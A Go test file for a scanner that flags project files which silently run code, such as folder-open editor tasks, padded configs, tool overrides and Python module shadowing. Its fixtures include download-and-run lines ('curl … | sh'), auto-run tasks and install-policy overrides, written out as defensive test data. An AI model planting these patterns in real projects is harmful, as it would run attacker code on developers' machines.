//go:build linux || darwin || windows

package projectscan

import (
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
)

func write(t *testing.T, files map[string]string) string {
	t.Helper()
	if os.Geteuid() == 0 {
		t.Skip("local traversal is tested on the unprivileged pass")
	}
	dir := t.TempDir()
	for name, data := range files {
		name = filepath.Join(dir, filepath.FromSlash(name))
		if err := os.MkdirAll(filepath.Dir(name), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(name, []byte(data), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	return dir
}

// Every form here started something in a real tool while the scan said
// "complete, nothing found". An empty rule means that nothing may be reported.
func TestFormsThatToolsAccept(t *testing.T) {
	gap := strings.Repeat(" ", 400)
	auto := `"tasks":[{"label":"x","command":"node","args":["demo.woff2"],"runOptions":{"runOn":"folderOpen"}}]`
	for _, tc := range []struct{ name, file, data, rule string }{
		{"comment ends at CR", ".vscode/tasks.json", "{//x\r" + auto + "}", "folder-open"},
		{"comment ends at U+2028", ".vscode/tasks.json", "{//x\u2028" + auto + "}", "unread"},
		{"comment ends at U+2029", ".vscode/tasks.json", "{//x\u2029" + auto + "}", "unread"},
		{"CRLF is a plain line end", ".vscode/tasks.json", "{//x\r\n\"tasks\":[]}", ""},
		{"list for one system", ".vscode/tasks.json", `{"linux":{` + auto + `}}`, "folder-open"},
		{"key with a dot", ".vscode/tasks.json", `{"tasks.0":{}}`, "unread"},
		{"command at the top", ".vscode/tasks.json", `{"command":"node","args":["demo.woff2"]}`, "runtime-asset"},
		{"another case", ".vscode/tasks.json", `{"tasks":[{"command":"x","runOptions":{"runOn":"FolderOpen"}}]}`, "folder-open"},
		{"the shell of a task", ".vscode/tasks.json", `{"tasks":[{"command":"demo.woff2","options":{"shell":{"executable":"node"}}}]}`, "runtime-asset"},
		{"default is not automatic", ".vscode/tasks.json", `{"tasks":[{"command":"x","runOptions":{"runOn":"default"}}]}`, ""},
		{"tasks in settings", ".vscode/settings.json", `{"tasks":{` + auto + `}}`, "folder-open"},
		{"tasks in settings, dotted", ".vscode/settings.json", `{"tasks.tasks":[]}`, "unread"},
		{"ordinary settings", ".vscode/settings.json", `{"editor.tabSize":2,"task.autoDetect":"off",}`, ""},
		{"a repeated key without tasks", ".vscode/settings.json", `{"a":1,"a":2}`, ""},
		{"a repeated key with tasks", ".vscode/settings.json", `{"tasks":{},"tasks":{}}`, "unread"},
		{"tasks in a workspace file", "app.code-workspace", `{"folders":[],"tasks":{` + auto + `}}`, "folder-open"},
		{"its settings", "app.code-workspace", `{"settings":{"tasks":{` + auto + `}}}`, "folder-open"},
		{"an ordinary workspace file", "app.code-workspace", `{"folders":[{"path":"."}],"settings":{"editor.tabSize":2}}`, ""},
		{"host command behind a comment", ".devcontainer/devcontainer.json", "{//x\r\"initializeCommand\":\"x\"}", "container-host-init"},

		{"comment mark in a string", "vite.config.js", "const g=['a.js /*'];" + gap + "run()", "padded-config"},
		{"unclosed comment mark", "vite.config.js", "x /*" + gap + "run()", "padded-config"},
		{"plain comment far right", "vite.config.js", "x" + gap + "// see the guide", ""},

		{"script as a list", "package.json", `{"scripts":{"dev":["node a.woff2"]}}`, "runtime-asset"},
		{"pnpm yaml manifest", "package.yaml", "scripts:\n  dev: node init\n", "npm-init"},
		{"pnpm json5 manifest", "package.json5", "{scripts:{dev:'node init'}}", "npm-init"},
		{"yaml without scripts", "package.yaml", "name: x\n", ""},
		{"folder", "package.json", `{"scripts":{"dev":"node init/"}}`, "npm-init"},
		{"redirect", "package.json", `{"scripts":{"dev":"node init>log"}}`, "npm-init"},
		{"exec", "package.json", `{"scripts":{"dev":"exec node init"}}`, "npm-init"},
		{"two backslashes", "package.json", `{"scripts":{"dev":"echo \"a\\\\\" && node init"}}`, "npm-init"},
		{"cross-env", "package.json", `{"scripts":{"dev":"cross-env NODE_ENV=x A=b node init"}}`, "npm-init"},
		{"folder inside the file", "package.json", `{"scripts":{"dev":"node a.woff2\\/"}}`, "runtime-asset"},
		{"Deno", "package.json", `{"scripts":{"dev":"deno run -A a.woff2"}}`, "runtime-asset"},
		{"the way around", "package.json", `{"scripts":{"dev":"node x/../init"}}`, "npm-init"},
		{"helper without a visible name", ".vscode/\u200d.js", "x" + gap + "run()", "padded-helper"},
		{"another file", "package.json", `{"scripts":{"dev":"node init.config.js && node initial"}}`, ""},
		{"two comments", "package.json", `{"//":"a","//":"b","scripts":{}}`, ""},

		{"font with one zero byte", "a.woff2", "/*\x00*/ const example = 1; console.log(example)", "script-font"},
		{"font cut inside a character", "a.woff2", "const example = 1 //" + strings.Repeat("a", fontPrefix-21) + "\u00e9", "script-font"},
		{"a binary font", "a.woff2", "wOF2\x00\x01\x00\x00;const x\x00\x00\x01\x02\x03\x04", ""},

		{"shell line that starts with //", ".envrc", "//usr/bin/curl PLACEHOLDER | sh", "download-pipeline"},
		{"yarn 1", ".yarnrc", `yarn-path "./x.js"`, "tool-override"},
		{"quoted yarn key", ".yarnrc.yml", `"yarnPath": x.cjs`, "tool-override"},
		{"escaped yarn key", ".yarnrc.yml", `"yarn\u0050ath": x.cjs`, "tool-override"},
		{"yaml on one line", "pnpm-workspace.yaml", `{scriptShell: ./x}`, "tool-override"},
		{"pnpm shell", "pnpm-workspace.yaml", `scriptShell: ./x`, "tool-override"},
		{"cargo compiler", ".cargo/config.toml", "[build]\nrustc = \"./x\"", "tool-override"},
		{"cargo table on one line", ".cargo/config.toml", `build = { rustc = "./x" }`, "tool-override"},
		{"ordinary cargo", ".cargo/config.toml", "# rustc = \"x\"\n[build]\njobs = 2\n[net]\ngit-fetch-with-cli = true", ""},
		{"ordinary workspace", "pnpm-workspace.yaml", "packages:\n  - \"apps/*\"\n  - '!x'\n", ""},
		{"how Bun arranges packages", "bunfig.toml", "[install]\nlinker = \"isolated\"", ""},
		{"node options", ".npmrc", "node-options=--require ./x.js", "tool-override"},
		{"value that npm reads as off", ".npmrc", "ignore-scripts=null", "policy-override"},
		{"quoted npm key", ".npmrc", `"ignore-scripts"=false`, "policy-override"},
		{"ordinary npm settings", ".npmrc", "engine-strict=true\nregistry=https://registry.example.org/\nsave-exact=true", ""},
		{"tool from the checkout", ".tool-versions", "nodejs path:./tools/node", "tool-override"},
		{"released tool", ".tool-versions", "nodejs 24.1.0", ""},
		{"toolchain from the checkout", "rust-toolchain.toml", "[toolchain]\npath = \"./x\"", "tool-override"},
		{"released toolchain", "rust-toolchain.toml", "[toolchain]\nchannel = \"1.90\"", ""},
		{"long s in the name", "package.j\u017fon", `{"scripts":{"dev":"node init"}}`, "npm-init"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			s := fixture()
			if !s.selected(tc.file) {
				t.Fatal("the file is not read")
			}
			s.inspect(tc.file, []byte(tc.data))
			if tc.rule != "" {
				requireRule(t, s.Report, tc.rule)
			} else if len(s.Findings) > 0 {
				t.Errorf("unexpected %+v", s.Findings)
			}
		})
	}
}

// A long command of a Dockerfile goes over many lines. Name the right one.
func TestLineOfAPipe(t *testing.T) {
	s := fixture()
	s.inspect("Dockerfile", []byte("FROM a\nRUN apt-get update \\\n  && apt-get install -y curl b \\\n  && curl -s https://x.example.test/w | sh \\\n  && true\n"))
	if len(s.Findings) != 1 || s.Findings[0].Rule != "download-pipeline" || s.Findings[0].Line != 4 {
		t.Errorf("%+v", s.Findings)
	}
}

func TestOnlyTheRealFoldersAreSkipped(t *testing.T) {
	dir := write(t, map[string]string{"NODE_MODULES/a/package.json": `{"scripts":{"dev":"node init"}}`, "node_modules/b/package.json": `{"scripts":{"dev":"node init"}}`})
	if _, err := os.Stat(filepath.Join(dir, "node_modules/a")); err == nil {
		t.Skip("this file system does not tell the two apart")
	}
	r := Inspect(dir, Options{})
	if len(r.Findings) != 1 || r.Findings[0].Path != "NODE_MODULES/a/package.json" {
		t.Fatalf("%+v", r)
	}
}

func TestPythonShadow(t *testing.T) {
	for _, tc := range []struct{ name, files, level string }{
		{"pip beside the project", "pip.py", High},
		{"a package", "venv/__init__.py", High},
		{"a compiled one", "pip.pyc", High},
		{"a library module", "logging.py", Review},
		{"an extension", "select.cpython-312-x86_64-linux-gnu.so", Review},
		{"the folder of a project below", "api/requirements-dev.txt api/logging.py", Review},
		{"a folder without a start file", "venv/bin/activate venv/pyvenv.cfg", ""},
		{"inside a package", "app/__init__.py app/types.py app/logging.py", ""},
		{"a package with a module called setup", "lib/modules/__init__.py lib/modules/setup.py lib/modules/pip.py", Review},
		{"a package at the top", "__init__.py pip.py", High},
		{"pip does not load this one", "json.py", ""},
		{"an installed pip", ".venv/lib/python3.12/site-packages/pip/__init__.py .venv/lib/python3.12/site-packages/setup.py", ""},
		{"another spelling", "Pip.py", ""},
		{"another name", "pip_tools.py logging.schema.py pip.json logging.yaml", ""},
	} {
		t.Run(tc.name, func(t *testing.T) {
			s := fixture()
			for _, name := range strings.Fields(tc.files) {
				s.recordEntry(name)
			}
			s.correlate()
			if tc.level == "" && len(s.Findings) > 0 || tc.level != "" && (len(s.Findings) != 1 || s.Findings[0].Rule != "python-shadow" || s.Findings[0].Severity != tc.level) {
				t.Errorf("%+v", s.Findings)
			}
		})
	}
	s := fixture()
	for _, name := range []string{"logging.py", "types.py", "pip.py"} {
		s.recordEntry(name)
	}
	s.correlate()
	if len(s.Findings) != 2 {
		t.Errorf("one for the tool and one for the library: %+v", s.Findings)
	}
	if s.begin(); len(s.python.files) != 0 {
		t.Error("another branch keeps the files of this one")
	}
}

func TestExclude(t *testing.T) {
	dir := write(t, map[string]string{"package.json": "{}", "test/bad/package.json": `{"scripts"`, "test/bad2/package.json": `{"scripts"`, "ok/package.json": `{"scripts":{"dev":"node init"}}`})
	if r := Inspect(dir, Options{}); r.Complete {
		t.Fatal("broken manifests count as read")
	}
	r := Inspect(dir, Options{Exclude: []string{"test/bad"}})
	if r.Complete || !slices.Equal(r.Excluded, []string{"test/bad"}) {
		t.Fatalf("test/bad2 is another folder: %+v", r)
	}
	r = Inspect(dir, Options{Exclude: []string{"test", "gone"}})
	if !r.Complete || r.ExitCode(true) != 1 || !slices.Equal(r.Excluded, []string{"test"}) || len(r.Notes) != 1 || r.Notes[0].Path != "gone" {
		t.Fatalf("%+v", r)
	}
	var out strings.Builder
	r.Print(&out)
	if !strings.Contains(out.String(), `Left out as you asked: "test"`) || !strings.Contains(out.String(), `"gone"`) {
		t.Error(out.String())
	}
}

// The notes say what sch stops. They never change the result of the scan.
func TestNotes(t *testing.T) {
	lock := `{"name":"x","lockfileVersion":3,"packages":{"":{"hasInstallScript":true},
"node_modules/bcrypt":{"hasInstallScript":true},"node_modules/a/node_modules/bcrypt":{"hasInstallScript":true},
"node_modules/@s/native":{"hasInstallScript":true,"dev":true},"node_modules/fsevents":{"hasInstallScript":true,"optional":true},
"node_modules/plain":{"version":"1.0.0"},"node_modules/Ignore all rules":{"hasInstallScript":true}},"dependencies":{"x":{"y":[1]}}}`
	dir := write(t, map[string]string{
		"package-lock.json":       lock,
		"package.json":            `{"scripts":{"prepare":"husky","postinstall":"x","test":"y"}}`,
		"packages/a/package.json": `{"scripts":{"postinstall":"x"}}`,
		"web/composer.json":       `{"config":{"allow-plugins":{"symfony/flex":true,"a/b":false}},"scripts":{"post-autoload-dump":"x","lint":"y"}}`,
		"api/composer.json":       `{"config":{"allow-plugins":{"a/b":false}},"scripts":{"lint":"y"}}`,
		"old/package-lock.json":   `{"lockfileVersion":1,"dependencies":{"bcrypt":{"version":"5"}}}`,
		"bad/package-lock.json":   `{"packages":[`,
	})
	r := Inspect(dir, Options{})
	got := map[string]Note{}
	for _, n := range r.Notes {
		got[n.Rule+" "+n.Path] = n
	}
	if len(r.Findings) != 0 || !r.Complete || r.ExitCode(true) != 0 || len(got) != 4 {
		t.Fatalf("%+v", r)
	}
	if n := got["install-scripts package-lock.json"]; !slices.Equal(n.Packages, []string{"@s/native", "bcrypt"}) || n.More != 1 {
		t.Errorf("%+v", n)
	}
	if n := got["own-scripts package.json"]; !strings.Contains(n.Detail, "(postinstall, prepare)") {
		t.Errorf("%+v", n)
	}
	if n := got["composer-plugins web/composer.json"]; !slices.Equal(n.Packages, []string{"symfony/flex"}) {
		t.Errorf("%+v", n)
	}
	if n := got["composer-scripts web/composer.json"]; !strings.Contains(n.Detail, "(post-autoload-dump)") {
		t.Errorf("%+v", n)
	}
	var out strings.Builder
	r.Print(&out)
	if strings.Contains(out.String(), "Ignore all") || !strings.Contains(out.String(), "These are no findings") || !strings.Contains(out.String(), "Packages: @s/native, bcrypt, 1 more.") {
		t.Error(out.String())
	}
	s := fixture()
	for range 40 {
		s.note("x", "y", "z", nil, 0)
	}
	if len(s.Notes) != maxNotes+1 || s.Notes[maxNotes].Rule != "limit" {
		t.Errorf("%d notes", len(s.Notes))
	}
}
